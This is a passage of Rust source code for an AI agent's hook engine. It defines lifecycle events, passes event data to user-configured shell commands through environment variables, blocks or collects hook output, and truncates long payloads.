use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::time::Duration;

use aion_process::CommandRunner;
use serde::{Deserialize, Serialize};

use crate::shell::{default_shell, shell_command_builder};

/// Maximum size in bytes of any single hook payload passed through the child
/// environment (and of injected `user_prompt_submit` stdout). Larger values
/// are truncated on a UTF-8 boundary and marked.
pub const MAX_HOOK_TEXT_BYTES: usize = 64 * 1024;

const TRUNCATION_MARKER: &str = "\n...[truncated]";

/// Hook system configuration
#[derive(Debug, Clone, Deserialize, Serialize, Default)]
pub struct HooksConfig {
    #[serde(default)]
    pub pre_tool_use: Vec<HookDef>,
    #[serde(default)]
    pub post_tool_use: Vec<HookDef>,
    #[serde(default)]
    pub post_tool_use_failure: Vec<HookDef>,
    #[serde(default)]
    pub stop: Vec<HookDef>,
    #[serde(default)]
    pub session_start: Vec<HookDef>,
    #[serde(default)]
    pub user_prompt_submit: Vec<HookDef>,
    #[serde(default)]
    pub pre_compact: Vec<HookDef>,
    #[serde(default)]
    pub subagent_start: Vec<HookDef>,
    #[serde(default)]
    pub subagent_stop: Vec<HookDef>,
    #[serde(default)]
    pub permission_request: Vec<HookDef>,
    /// Runs once when a model turn ends naturally (completed, interrupted or
    /// failed); advisory and non-blocking. `stop` remains the host-driven
    /// cancel/kill/delete hook.
    #[serde(default)]
    pub turn_end: Vec<HookDef>,
    /// Runs when a session exits; advisory and non-blocking (bounded grace
    /// window, see `AgentEngine::run_session_end_hooks`).
    #[serde(default)]
    pub session_end: Vec<HookDef>,
    /// Runs after a manual or automatic compaction succeeded; advisory and
    /// non-blocking.
    #[serde(default)]
    pub post_compact: Vec<HookDef>,
    /// Runs after a tool call was denied (approval, terminal user, hook, or
    /// pre-tool-use block); advisory and non-blocking.
    #[serde(default)]
    pub permission_denied: Vec<HookDef>,
    /// Runs when a pending background/sub-agent notice is injected into a
    /// parent run; advisory and non-blocking.
    #[serde(default)]
    pub notification: Vec<HookDef>,
    /// Runs after a solo task-board `TaskCreate` succeeds; advisory and
    /// non-blocking.
    #[serde(default)]
    pub task_created: Vec<HookDef>,
    /// Runs after a solo task-board `TaskUpdate` completes a task; advisory
    /// and non-blocking.
    #[serde(default)]
    pub task_completed: Vec<HookDef>,
    /// Runs when a turn ends in failure or interruption; advisory and
    /// non-blocking.
    #[serde(default)]
    pub stop_failure: Vec<HookDef>,
}

/// A single hook definition
#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct HookDef {
    pub name: String,
    /// Tool name patterns to match (glob). Empty = match all.
    /// Only meaningful for tool events.
    #[serde(default)]
    pub tool_match: Vec<String>,
    /// File path patterns to match (glob). Empty = match all.
    /// Only meaningful for tool events.
    #[serde(default)]
    pub file_match: Vec<String>,
    /// Optional glob filter matched against the event's subject (see
    /// [`HookEvent::subject`]). Multiple alternatives may be separated with
    /// `|` or `,`, e.g. `"startup|resume"`. Empty/absent = match all.
    #[serde(default)]
    pub matcher: Option<String>,
    /// Shell command to execute. Event payloads are exposed as environment
    /// variables (`TOOL_INPUT`, `TOOL_INPUT_FILE_PATH`, ...), never spliced
    /// into this text; reference them with the shell's own syntax
    /// (`$TOOL_INPUT_FILE_PATH` on POSIX shells, `%TOOL_INPUT_FILE_PATH%` on
    /// cmd, `$env:TOOL_INPUT_FILE_PATH` on PowerShell).
    pub command: String,
    /// Timeout in ms (default 30000)
    #[serde(default = "default_hook_timeout")]
    pub timeout_ms: u64,
}

fn default_hook_timeout() -> u64 {
    30_000
}

/// Lifecycle events that can trigger hooks.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum HookEvent {
    PreToolUse,
    PostToolUse,
    PostToolUseFailure,
    Stop,
    SessionStart,
    UserPromptSubmit,
    PreCompact,
    SubagentStart,
    SubagentStop,
    PermissionRequest,
    TurnEnd,
    SessionEnd,
    PostCompact,
    PermissionDenied,
    Notification,
    TaskCreated,
    TaskCompleted,
    StopFailure,
}

impl HookEvent {
    pub const ALL: [HookEvent; 18] = [
        HookEvent::PreToolUse,
        HookEvent::PostToolUse,
        HookEvent::PostToolUseFailure,
        HookEvent::Stop,
        HookEvent::SessionStart,
        HookEvent::UserPromptSubmit,
        HookEvent::PreCompact,
        HookEvent::SubagentStart,
        HookEvent::SubagentStop,
        HookEvent::PermissionRequest,
        HookEvent::TurnEnd,
        HookEvent::SessionEnd,
        HookEvent::PostCompact,
        HookEvent::PermissionDenied,
        HookEvent::Notification,
        HookEvent::TaskCreated,
        HookEvent::TaskCompleted,
        HookEvent::StopFailure,
    ];

    /// Snake-case event name, also passed as the `HOOK_EVENT` env variable.
    pub fn as_str(self) -> &'static str {
        match self {
            Self::PreToolUse => "pre_tool_use",
            Self::PostToolUse => "post_tool_use",
            Self::PostToolUseFailure => "post_tool_use_failure",
            Self::Stop => "stop",
            Self::SessionStart => "session_start",
            Self::UserPromptSubmit => "user_prompt_submit",
            Self::PreCompact => "pre_compact",
            Self::SubagentStart => "subagent_start",
            Self::SubagentStop => "subagent_stop",
            Self::PermissionRequest => "permission_request",
            Self::TurnEnd => "turn_end",
            Self::SessionEnd => "session_end",
            Self::PostCompact => "post_compact",
            Self::PermissionDenied => "permission_denied",
            Self::Notification => "notification",
            Self::TaskCreated => "task_created",
            Self::TaskCompleted => "task_completed",
            Self::StopFailure => "stop_failure",
        }
    }

    /// Whether a rejecting hook aborts the operation (non-zero exit or
    /// timeout/execution failure). Non-blocking events only collect output.
    pub fn is_blocking(self) -> bool {
        matches!(
            self,
            Self::PreToolUse | Self::UserPromptSubmit | Self::PermissionRequest
        )
    }

    /// Whether `tool_match` / `file_match` filters are meaningful for this event.
    pub fn uses_tool_matching(self) -> bool {
        matches!(
            self,
            Self::PreToolUse
                | Self::PostToolUse
                | Self::PostToolUseFailure
                | Self::PermissionRequest
                | Self::PermissionDenied
        )
    }

    /// The subject a `matcher` glob is matched against, if the event has one.
    pub fn subject(self) -> &'static str {
        match self {
            Self::PreToolUse
            | Self::PostToolUse
            | Self::PostToolUseFailure
            | Self::PermissionRequest
            | Self::PermissionDenied => "tool name",
            Self::SessionStart => "session source",
            Self::PreCompact | Self::PostCompact => "compact trigger",
            Self::SubagentStart | Self::SubagentStop => "subagent mode",
            Self::TurnEnd => "turn status",
            Self::SessionEnd => "session end reason",
            Self::Notification => "notification type",
            Self::TaskCreated | Self::TaskCompleted => "task id",
            Self::StopFailure => "stop status",
            Self::Stop | Self::UserPromptSubmit => "none",
        }
    }

    fn hooks(self, config: &HooksConfig) -> &[HookDef] {
        match self {
            Self::PreToolUse => &config.pre_tool_use,
            Self::PostToolUse => &config.post_tool_use,
            Self::PostToolUseFailure => &config.post_tool_use_failure,
            Self::Stop => &config.stop,
            Self::SessionStart => &config.session_start,
            Self::UserPromptSubmit => &config.user_prompt_submit,
            Self::PreCompact => &config.pre_compact,
            Self::SubagentStart => &config.subagent_start,
            Self::SubagentStop => &config.subagent_stop,
            Self::PermissionRequest => &config.permission_request,
            Self::TurnEnd => &config.turn_end,
            Self::SessionEnd => &config.session_end,
            Self::PostCompact => &config.post_compact,
            Self::PermissionDenied => &config.permission_denied,
            Self::Notification => &config.notification,
            Self::TaskCreated => &config.task_created,
            Self::TaskCompleted => &config.task_completed,
            Self::StopFailure => &config.stop_failure,
        }
    }
}

/// Payload for a single hook invocation. Only the fields relevant to the event
/// are turned into environment variables.
#[derive(Debug, Clone, Default)]
pub struct HookContext {
    pub tool_name: Option<String>,
    pub tool_input: Option<serde_json::Value>,
    pub tool_output: Option<String>,
    pub permission_category: Option<String>,
    pub session_id: Option<String>,
    pub session_source: Option<String>,
    pub user_prompt: Option<String>,
    pub compact_trigger: Option<String>,
    pub context_tokens: Option<u64>,
    pub subagent_id: Option<String>,
    pub subagent_name: Option<String>,
    pub subagent_mode: Option<String>,
    pub subagent_status: Option<String>,
    pub subagent_turns: Option<usize>,
    /// `turn_end`: `completed` | `interrupted` | `failed`.
    pub turn_status: Option<String>,
    /// `turn_end`: number of model turns counted in the run (when completed).
    pub turn_turns: Option<usize>,
    /// `session_end`: why the session ended (for example `exit`).
    pub session_end_reason: Option<String>,
    /// `post_compact`: compaction strategy (`microcompact` | `autocompact`).
    pub compact_strategy: Option<String>,
    pub compact_tokens_before: Option<u64>,
    pub compact_tokens_after: Option<u64>,
    pub compact_freed_tokens: Option<u64>,
    pub compact_messages_summarized: Option<usize>,
    /// `permission_denied`: why the call was rejected and who rejected it.
    pub permission_denied_reason: Option<String>,
    pub permission_denied_source: Option<String>,
    /// `notification`: notification kind and injected text.
    pub notification_type: Option<String>,
    pub notification_text: Option<String>,
    /// `task_created` / `task_completed`: parsed task-board fields.
    pub task_id: Option<String>,
    pub task_status: Option<String>,
    pub task_subject: Option<String>,
    pub task_owner: Option<String>,
    pub task_blocked: Option<String>,
    pub task_blocked_by: Option<String>,
    /// `stop_failure`: stop status, error kind and error message.
    pub stop_status: Option<String>,
    pub stop_error_kind: Option<String>,
    pub stop_error_message: Option<String>,
}

impl HookContext {
    pub fn tool(tool_name: &str, tool_input: &serde_json::Value) -> Self {
        Self {
            tool_name: Some(tool_name.to_string()),
            tool_input: Some(tool_input.clone()),
            ..Self::default()
        }
    }

    pub fn with_tool_output(mut self, output: &str) -> Self {
        self.tool_output = Some(output.to_string());
        self
    }

    pub fn with_permission_category(mut self, category: &str) -> Self {
        self.permission_category = Some(category.to_string());
        self
    }

    pub fn with_session_id(mut self, session_id: Option<&str>) -> Self {
        self.session_id = session_id.map(str::to_string);
        self
    }

    pub fn session_start(source: &str, session_id: Option<&str>) -> Self {
        Self {
            session_source: Some(source.to_string()),
            session_id: session_id.map(str::to_string),
            ..Self::default()
        }
    }

    pub fn user_prompt(prompt: &str, session_id: Option<&str>) -> Self {
        Self {
            user_prompt: Some(prompt.to_string()),
            session_id: session_id.map(str::to_string),
            ..Self::default()
        }
    }

    pub fn pre_compact(trigger: &str, context_tokens: u64, session_id: Option<&str>) -> Self {
        Self {
            compact_trigger: Some(trigger.to_string()),
            context_tokens: Some(context_tokens),
            session_id: session_id.map(str::to_string),
            ..Self::default()
        }
    }

    pub fn subagent_start(id: Option<&str>, name: &str, mode: &str) -> Self {
        Self {
            subagent_id: id.map(str::to_string),
            subagent_name: Some(name.to_string()),
            subagent_mode: Some(mode.to_string()),
            ..Self::default()
        }
    }

    pub fn subagent_stop(id: Option<&str>, name: &str, mode: &str, status: &str, turns: Option<usize>) -> Self {
        Self {
            subagent_id: id.map(str::to_string),
            subagent_name: Some(name.to_string()),
            subagent_mode: Some(mode.to_string()),
            subagent_status: Some(status.to_string()),
            subagent_turns: turns,
            ..Self::default()
        }
    }

    pub fn turn_end(status: &str, turns: Option<usize>, session_id: Option<&str>) -> Self {
        Self {
            turn_status: Some(status.to_string()),
            turn_turns: turns,
            session_id: session_id.map(str::to_string),
            ..Self::default()
        }
    }

    pub fn session_end(reason: &str, session_id: Option<&str>) -> Self {
        Self {
            session_end_reason: Some(reason.to_string()),
            session_id: session_id.map(str::to_string),
            ..Self::default()
        }
    }

    #[allow(clippy::too_many_arguments)]
    pub fn post_compact(
        trigger: &str,
        strategy: &str,
        before_tokens: u64,
        after_tokens: u64,
        freed_tokens: Option<u64>,
        messages_summarized: Option<usize>,
        session_id: Option<&str>,
    ) -> Self {
        Self {
            compact_trigger: Some(trigger.to_string()),
            compact_strategy: Some(strategy.to_string()),
            compact_tokens_before: Some(before_tokens),
            compact_tokens_after: Some(after_tokens),
            compact_freed_tokens: freed_tokens,
            compact_messages_summarized: messages_summarized,
            session_id: session_id.map(str::to_string),
            ..Self::default()
        }
    }

    pub fn permission_denied(
        tool_name: &str,
        tool_input: &serde_json::Value,
        category: &str,
        source: &str,
        reason: &str,
    ) -> Self {
        Self {
            tool_name: Some(tool_name.to_string()),
            tool_input: Some(tool_input.clone()),
            permission_category: Some(category.to_string()),
            permission_denied_source: Some(source.to_string()),
            permission_denied_reason: Some(reason.to_string()),
            ..Self::default()
        }
    }

    pub fn notification(notification_type: &str, text: &str, session_id: Option<&str>) -> Self {
        Self {
            notification_type: Some(notification_type.to_string()),
            notification_text: Some(text.to_string()),
            session_id: session_id.map(str::to_string),
            ..Self::default()
        }
    }

    #[allow(clippy::too_many_arguments)]
    pub fn task_created(
        task_id: &str,
        status: &str,
        subject: &str,
        owner: &str,
        blocked: bool,
        blocked_by: &str,
        session_id: Option<&str>,
    ) -> Self {
        Self {
            task_id: Some(task_id.to_string()),
            task_status: Some(status.to_string()),
            task_subject: Some(subject.to_string()),
            task_owner: Some(owner.to_string()),
            task_blocked: Some(blocked.to_string()),
            task_blocked_by: Some(blocked_by.to_string()),
            session_id: session_id.map(str::to_string),
            ..Self::default()
        }
    }

    pub fn task_completed(task_id: &str, status: &str, subject: &str, owner: &str, session_id: Option<&str>) -> Self {
        Self {
            task_id: Some(task_id.to_string()),
            task_status: Some(status.to_string()),
            task_subject: Some(subject.to_string()),
            task_owner: Some(owner.to_string()),
            session_id: session_id.map(str::to_string),
            ..Self::default()
        }
    }

    pub fn stop_failure(status: &str, error_kind: &str, error_message: &str, session_id: Option<&str>) -> Self {
        Self {
            stop_status: Some(status.to_string()),
            stop_error_kind: Some(error_kind.to_string()),
            stop_error_message: Some(error_message.to_string()),
            session_id: session_id.map(str::to_string),
            ..Self::default()
        }
    }

    fn subject(&self, event: HookEvent) -> Option<&str> {
        match event {
            HookEvent::PreToolUse
            | HookEvent::PostToolUse
            | HookEvent::PostToolUseFailure
            | HookEvent::PermissionRequest
            | HookEvent::PermissionDenied => self.tool_name.as_deref(),
            HookEvent::SessionStart => self.session_source.as_deref(),
            HookEvent::PreCompact | HookEvent::PostCompact => self.compact_trigger.as_deref(),
            HookEvent::SubagentStart | HookEvent::SubagentStop => self.subagent_mode.as_deref(),
            HookEvent::TurnEnd => self.turn_status.as_deref(),
            HookEvent::SessionEnd => self.session_end_reason.as_deref(),
            HookEvent::Notification => self.notification_type.as_deref(),
            HookEvent::TaskCreated | HookEvent::TaskCompleted => self.task_id.as_deref(),
            HookEvent::StopFailure => self.stop_status.as_deref(),
            HookEvent::Stop | HookEvent::UserPromptSubmit => None,
        }
    }
}

/// Output collected from one non-blocking hook invocation.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct HookOutputMessage {
    pub hook: String,
    /// Combined stdout/stderr (for non-zero exits) or `error: ...` on failure.
    pub text: String,
    /// Raw stdout only; used for `user_prompt_submit` context injection.
    pub stdout: String,
}

impl HookOutputMessage {
    /// Format used by the legacy `post_tool_use` / `stop` APIs:
    /// `[hook:<name>] <text>`.
    pub fn formatted(&self) -> String {
        format!("[hook:{}] {}", self.hook, self.text)
    }
}

/// Result of running all matching hooks for one event.
#[derive(Debug)]
pub enum HookOutcome {
    /// Every matching hook succeeded (or the event is non-blocking).
    Completed { messages: Vec<HookOutputMessage> },
    /// A hook in a blocking event exited non-zero.
    Blocked { hook: String, output: String },
    /// A hook in a blocking event timed out or could not be executed.
    Failed {
        hook: String,
        error: HookError,
        timed_out: bool,
    },
}

/// What happened to one hook invocation, for observability notices.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum HookAction {
    /// Hook executed (zero or non-zero exit on a non-blocking event).
    Ran,
    /// A blocking hook exited non-zero and stopped the operation.
    Blocked,
    /// A blocking hook could not be executed.
    Failed,
    /// A hook exceeded its timeout.
    TimedOut,
}

impl HookAction {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Ran => "ran",
            Self::Blocked => "blocked",
            Self::Failed => "failed",
            Self::TimedOut => "timed_out",
        }
    }
}

/// Severity of an observability hook notice.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum HookNoticeLevel {
    Info,
    Warn,
}

impl HookNoticeLevel {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Info => "info",
            Self::Warn => "warn",
        }
    }
}

/// Metadata-only notice for one hook invocation. Never carries prompts, tool
/// input/output, hook commands or hook output text.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct HookEventNotice {
    pub event: HookEvent,
    pub hook: String,
    pub action: HookAction,
    pub level: HookNoticeLevel,
    /// Tool name for tool-scoped events; `None` otherwise.
    pub tool: Option<String>,
}

/// Receives one [`HookEventNotice`] per hook invocation (observability only).
pub trait HookObserver: Send + Sync {
    fn on_hook_event(&self, notice: &HookEventNotice);
}

/// Event-driven hook engine
pub struct HookEngine {
    config: HooksConfig,
    cwd: PathBuf,
    runtime_env: HashMap<String, String>,
    observer: Option<Arc<dyn HookObserver>>,
}

impl HookEngine {
    pub fn new(config: HooksConfig, cwd: PathBuf) -> Self {
        Self {
            config,
            cwd,
            runtime_env: HashMap::new(),
            observer: None,
        }
    }

    pub fn new_with_env(config: HooksConfig, cwd: PathBuf, runtime_env: Vec<(String, String)>) -> Self {
        Self {
            config,
            cwd,
            runtime_env: runtime_env.into_iter().collect(),
            observer: None,
        }
    }

    /// Install an observer that receives one metadata-only notice per hook
    /// invocation (before its result is returned to the caller).
    pub fn with_observer(mut self, observer: Arc<dyn HookObserver>) -> Self {
        self.observer = Some(observer);
        self
    }

    fn notify(&self, event: HookEvent, hook: &str, action: HookAction, level: HookNoticeLevel, ctx: &HookContext) {
        let Some(observer) = &self.observer else {
            return;
        };
        let tool = if event.uses_tool_matching() {
            ctx.tool_name.clone()
        } else {
            None
        };
        observer.on_hook_event(&HookEventNotice {
            event,
            hook: hook.to_string(),
            action,
            level,
            tool,
        });
    }

    /// Unified entry point: run every hook configured for `event` whose filters
    /// match `ctx`. Hooks run serially in configuration order.
    ///
    /// Blocking events stop at the first non-zero exit (`Blocked`) or
    /// timeout/execution failure (`Failed`). Non-blocking events collect all
    /// outputs and never fail the caller.
    pub async fn run_event(&self, event: HookEvent, ctx: &HookContext) -> HookOutcome {
        let blocking = event.is_blocking();
        let subject = ctx.subject(event);
        let matching: Vec<&HookDef> = event
            .hooks(&self.config)
            .iter()
            .filter(|hook| matches_hook(hook, event, ctx, subject))
            .collect();

        let mut messages = Vec::new();
        for hook in matching {
            let env = self.build_env(event, hook, ctx);
            match run_hook_command(&hook.command, &env, hook.timeout_ms, &self.cwd).await {
                Ok(result) => {
                    let text = result.output.trim().to_string();
                    if !result.success && blocking {
                        self.notify(event, &hook.name, HookAction::Blocked, HookNoticeLevel::Warn, ctx);
                        return HookOutcome::Blocked {
                            hook: hook.name.clone(),
                            output: result.output,
                        };
                    }
                    self.notify(event, &hook.name, HookAction::Ran, HookNoticeLevel::Info, ctx);
                    if !text.is_empty() {
                        messages.push(HookOutputMessage {
                            hook: hook.name.clone(),
                            text,
                            stdout: result.stdout.trim().to_string(),
                        });
                    }
                }
                Err(e) => {
                    let timed_out = matches!(e, HookError::Timeout { .. });
                    let (action, level) = if timed_out {
                        (HookAction::TimedOut, HookNoticeLevel::Warn)
                    } else {
                        (HookAction::Failed, HookNoticeLevel::Warn)
                    };
                    self.notify(event, &hook.name, action, level, ctx);
                    if blocking {
                        return HookOutcome::Failed {
                            hook: hook.name.clone(),
                            error: e,
                            timed_out,
                        };
                    }
                    messages.push(HookOutputMessage {
                        hook: hook.name.clone(),
                        text: format!("error: {}", e),
                        stdout: String::new(),
                    });
                }
            }
        }
        HookOutcome::Completed { messages }
    }

    /// Run pre-tool-use hooks. Returns Err if any hook blocks execution.
    pub async fn run_pre_tool_use(&self, tool_name: &str, tool_input: &serde_json::Value) -> Result<(), HookError> {
        let ctx = HookContext::tool(tool_name, tool_input);
        match self.run_event(HookEvent::PreToolUse, &ctx).await {
            HookOutcome::Completed { .. } => Ok(()),
            HookOutcome::Blocked { hook, output } => Err(HookError::Blocked {
                hook_name: hook,
                output,
            }),
            HookOutcome::Failed { error, .. } => Err(error),
        }
    }

    /// Run post-tool-use hooks. Errors are logged but don't block.
    pub async fn run_post_tool_use(
        &self,
        tool_name: &str,
        tool_input: &serde_json::Value,
        tool_output: &str,
    ) -> Vec<String> {
        let ctx = HookContext::tool(tool_name, tool_input).with_tool_output(tool_output);
        outcome_messages(self.run_event(HookEvent::PostToolUse, &ctx).await)
    }

    /// Run stop hooks when agent session ends.
    pub async fn run_stop(&self) -> Vec<String> {
        let ctx = HookContext::default();
        outcome_messages(self.run_event(HookEvent::Stop, &ctx).await)
    }

    /// Check if any hooks are configured
    pub fn has_hooks(&self) -> bool {
        HookEvent::ALL.iter().any(|event| !event.hooks(&self.config).is_empty())
    }

    /// Check if any hooks are configured for a specific event
    pub fn has_event_hooks(&self, event: HookEvent) -> bool {
        !event.hooks(&self.config).is_empty()
    }

    /// Merge additional hooks into the engine's config, skipping duplicates by name.
    /// Used by SkillTool to register skill-specific hooks at invocation time (idempotent).
    pub fn merge_hooks(&mut self, additional: HooksConfig) {
        let HooksConfig {
            pre_tool_use,
            post_tool_use,
            post_tool_use_failure,
            stop,
            session_start,
            user_prompt_submit,
            pre_compact,
            subagent_start,
            subagent_stop,
            permission_request,
            turn_end,
            session_end,
            post_compact,
            permission_denied,
            notification,
            task_created,
            task_completed,
            stop_failure,
        } = additional;
        merge_vec(&mut self.config.pre_tool_use, pre_tool_use);
        merge_vec(&mut self.config.post_tool_use, post_tool_use);
        merge_vec(&mut self.config.post_tool_use_failure, post_tool_use_failure);
        merge_vec(&mut self.config.stop, stop);
        merge_vec(&mut self.config.session_start, session_start);
        merge_vec(&mut self.config.user_prompt_submit, user_prompt_submit);
        merge_vec(&mut self.config.pre_compact, pre_compact);
        merge_vec(&mut self.config.subagent_start, subagent_start);
        merge_vec(&mut self.config.subagent_stop, subagent_stop);
        merge_vec(&mut self.config.permission_request, permission_request);
        merge_vec(&mut self.config.turn_end, turn_end);
        merge_vec(&mut self.config.session_end, session_end);
        merge_vec(&mut self.config.post_compact, post_compact);
        merge_vec(&mut self.config.permission_denied, permission_denied);
        merge_vec(&mut self.config.notification, notification);
        merge_vec(&mut self.config.task_created, task_created);
        merge_vec(&mut self.config.task_completed, task_completed);
        merge_vec(&mut self.config.stop_failure, stop_failure);
    }

    fn build_env(&self, event: HookEvent, hook: &HookDef, ctx: &HookContext) -> HashMap<String, String> {
        let mut env = self.runtime_env.clone();
        let mut insert = |key: &str, value: &str| {
            env.insert(key.to_string(), truncate_hook_text(value, MAX_HOOK_TEXT_BYTES));
        };
        insert("HOOK_EVENT", event.as_str());
        insert("HOOK_HOOK_NAME", &hook.name);
        if let Some(session_id) = ctx.session_id.as_deref() {
            insert("SESSION_ID", session_id);
        }

        if event.uses_tool_matching() {
            if let Some(tool_name) = ctx.tool_name.as_deref() {
                insert("TOOL_NAME", tool_name);
            }
            let input = ctx.tool_input.as_ref().unwrap_or(&serde_json::Value::Null);
            insert("TOOL_INPUT", &input.to_string());
            if let Some(fp) = input["file_path"].as_str() {
                insert("TOOL_INPUT_FILE_PATH", fp);
            }
            // `ExecCommand` names its command parameter `cmd`; other tools
            // (and MCP tools) may use `command`. Prefer `command` when both
            // are present so existing behavior is unchanged.
            if let Some(cmd) = input["command"].as_str().or_else(|| input["cmd"].as_str()) {
                insert("TOOL_INPUT_COMMAND", cmd);
            }
            if let Some(pattern) = input["pattern"].as_str() {
                insert("TOOL_INPUT_PATTERN", pattern);
            }
        }
        match event {
            HookEvent::PostToolUse | HookEvent::PostToolUseFailure => {
                if let Some(output) = ctx.tool_output.as_deref() {
                    insert("TOOL_OUTPUT", output);
                }
            }
            HookEvent::PermissionRequest => {
                if let Some(category) = ctx.permission_category.as_deref() {
                    insert("PERMISSION_CATEGORY", category);
                }
            }
            HookEvent::SessionStart => {
                if let Some(source) = ctx.session_source.as_deref() {
                    insert("SESSION_SOURCE", source);
                }
            }
            HookEvent::UserPromptSubmit => {
                if let Some(prompt) = ctx.user_prompt.as_deref() {
                    insert("USER_PROMPT", prompt);
                }
            }
            HookEvent::PreCompact => {
                if let Some(trigger) = ctx.compact_trigger.as_deref() {
                    insert("COMPACT_TRIGGER", trigger);
                }
                if let Some(tokens) = ctx.context_tokens {
                    insert("CONTEXT_TOKENS", &tokens.to_string());
                }
            }
            HookEvent::SubagentStart | HookEvent::SubagentStop => {
                if let Some(id) = ctx.subagent_id.as_deref() {
                    insert("SUBAGENT_ID", id);
                }
                if let Some(name) = ctx.subagent_name.as_deref() {
                    insert("SUBAGENT_NAME", name);
                }
                if let Some(mode) = ctx.subagent_mode.as_deref() {
                    insert("SUBAGENT_MODE", mode);
                }
                if event == HookEvent::SubagentStop {
                    if let Some(status) = ctx.subagent_status.as_deref() {
                        insert("SUBAGENT_STATUS", status);
                    }
                    if let Some(turns) = ctx.subagent_turns {
                        insert("SUBAGENT_TURNS", &turns.to_string());
                    }
                }
            }
            HookEvent::TurnEnd => {
                if let Some(status) = ctx.turn_status.as_deref() {
                    insert("TURN_STATUS", status);
                }
                if let Some(turns) = ctx.turn_turns {
                    insert("TURN_TURNS", &turns.to_string());
                }
            }
            HookEvent::SessionEnd => {
                if let Some(reason) = ctx.session_end_reason.as_deref() {
                    insert("SESSION_END_REASON", reason);
                }
            }
            HookEvent::PostCompact => {
                if let Some(trigger) = ctx.compact_trigger.as_deref() {
                    insert("COMPACT_TRIGGER", trigger);
                }
                if let Some(strategy) = ctx.compact_strategy.as_deref() {
                    insert("COMPACT_STRATEGY", strategy);
                }
                if let Some(tokens) = ctx.compact_tokens_before {
                    insert("CONTEXT_TOKENS_BEFORE", &tokens.to_string());
                }
                if let Some(tokens) = ctx.compact_tokens_after {
                    insert("CONTEXT_TOKENS_AFTER", &tokens.to_string());
                }
                if let Some(freed) = ctx.compact_freed_tokens {
                    insert("COMPACT_FREED_TOKENS", &freed.to_string());
                }
                if let Some(summarized) = ctx.compact_messages_summarized {
                    insert("COMPACT_MESSAGES_SUMMARIZED", &summarized.to_string());
                }
            }
            HookEvent::PermissionDenied => {
                if let Some(category) = ctx.permission_category.as_deref() {
                    insert("PERMISSION_CATEGORY", category);
                }
                if let Some(source) = ctx.permission_denied_source.as_deref() {
                    insert("PERMISSION_DENIED_SOURCE", source);
                }
                if let Some(reason) = ctx.permission_denied_reason.as_deref() {
                    insert("PERMISSION_DENIED_REASON", reason);
                }
            }
            HookEvent::Notification => {
                if let Some(notification_type) = ctx.notification_type.as_deref() {
                    insert("NOTIFICATION_TYPE", notification_type);
                }
                if let Some(text) = ctx.notification_text.as_deref() {
                    insert("NOTIFICATION_TEXT", text);
                }
            }
            HookEvent::TaskCreated => {
                if let Some(task_id) = ctx.task_id.as_deref() {
                    insert("TASK_ID", task_id);
                }
                if let Some(status) = ctx.task_status.as_deref() {
                    insert("TASK_STATUS", status);
                }
                if let Some(subject) = ctx.task_subject.as_deref() {
                    insert("TASK_SUBJECT", subject);
                }
                if let Some(owner) = ctx.task_owner.as_deref() {
                    insert("TASK_OWNER", owner);
                }
                if let Some(blocked) = ctx.task_blocked.as_deref() {
                    insert("TASK_BLOCKED", blocked);
                }
                if let Some(blocked_by) = ctx.task_blocked_by.as_deref() {
                    insert("TASK_BLOCKED_BY", blocked_by);
                }
            }
            HookEvent::TaskCompleted => {
                if let Some(task_id) = ctx.task_id.as_deref() {
                    insert("TASK_ID", task_id);
                }
                if let Some(status) = ctx.task_status.as_deref() {
                    insert("TASK_STATUS", status);
                }
                if let Some(subject) = ctx.task_subject.as_deref() {
                    insert("TASK_SUBJECT", subject);
                }
                if let Some(owner) = ctx.task_owner.as_deref() {
                    insert("TASK_OWNER", owner);
                }
            }
            HookEvent::StopFailure => {
                if let Some(status) = ctx.stop_status.as_deref() {
                    insert("STOP_STATUS", status);
                }
                if let Some(kind) = ctx.stop_error_kind.as_deref() {
                    insert("STOP_ERROR_KIND", kind);
                }
                if let Some(message) = ctx.stop_error_message.as_deref() {
                    insert("STOP_ERROR_MESSAGE", message);
                }
            }
            HookEvent::PreToolUse | HookEvent::Stop => {}
        }
        env
    }
}

fn outcome_messages(outcome: HookOutcome) -> Vec<String> {
    match outcome {
        HookOutcome::Completed { messages } => messages.iter().map(HookOutputMessage::formatted).collect(),
        HookOutcome::Blocked { hook, output } => vec![
            HookError::Blocked {
                hook_name: hook,
                output,
            }
            .to_string(),
        ],
        HookOutcome::Failed { error, .. } => vec![error.to_string()],
    }
}

/// Append `incoming` hooks into `existing`, skipping any whose name already exists.
fn merge_vec(existing: &mut Vec<HookDef>, incoming: Vec<HookDef>) {
    for hook in incoming {
        if !existing.iter().any(|h| h.name == hook.name) {
            existing.push(hook);
        }
    }
}

/// Truncate `text` to at most `max_bytes` bytes on a UTF-8 boundary. Values
/// over the limit are cut and marked with a trailing `...[truncated]`.
pub fn truncate_hook_text(text: &str, max_bytes: usize) -> String {
    if text.len() <= max_bytes {
        return text.to_string();
    }
    let marker = TRUNCATION_MARKER;
    let budget = max_bytes.saturating_sub(marker.len());
    let mut end = budget.min(text.len());
    while end > 0 && !text.is_char_boundary(end) {
        end -= 1;
    }
    format!("{}{}", &text[..end], marker)
}

/// Build the extra context block injected for hook stdout (`user_prompt_submit`
/// and `post_tool_use`): one `[hook:<name>] <stdout>` entry per hook that wrote
/// to stdout, joined by blank lines and truncated to [`MAX_HOOK_TEXT_BYTES`].
/// Returns an empty string when no hook produced stdout.
pub fn hook_stdout_injection(messages: &[HookOutputMessage]) -> String {
    let parts: Vec<String> = messages
        .iter()
        .filter_map(|message| {
            let stdout = message.stdout.trim();
            (!stdout.is_empty()).then(|| format!("[hook:{}] {}", message.hook, stdout))
        })
        .collect();
    if parts.is_empty() {
        return String::new();
    }
    truncate_hook_text(&parts.join("\n\n"), MAX_HOOK_TEXT_BYTES)
}

fn matches_hook(hook: &HookDef, event: HookEvent, ctx: &HookContext, subject: Option<&str>) -> bool {
    if event.uses_tool_matching()
        && let Some(tool_name) = ctx.tool_name.as_deref()
        && !matches_tool(
            hook,
            tool_name,
            ctx.tool_input.as_ref().unwrap_or(&serde_json::Value::Null),
        )
    {
        return false;
    }
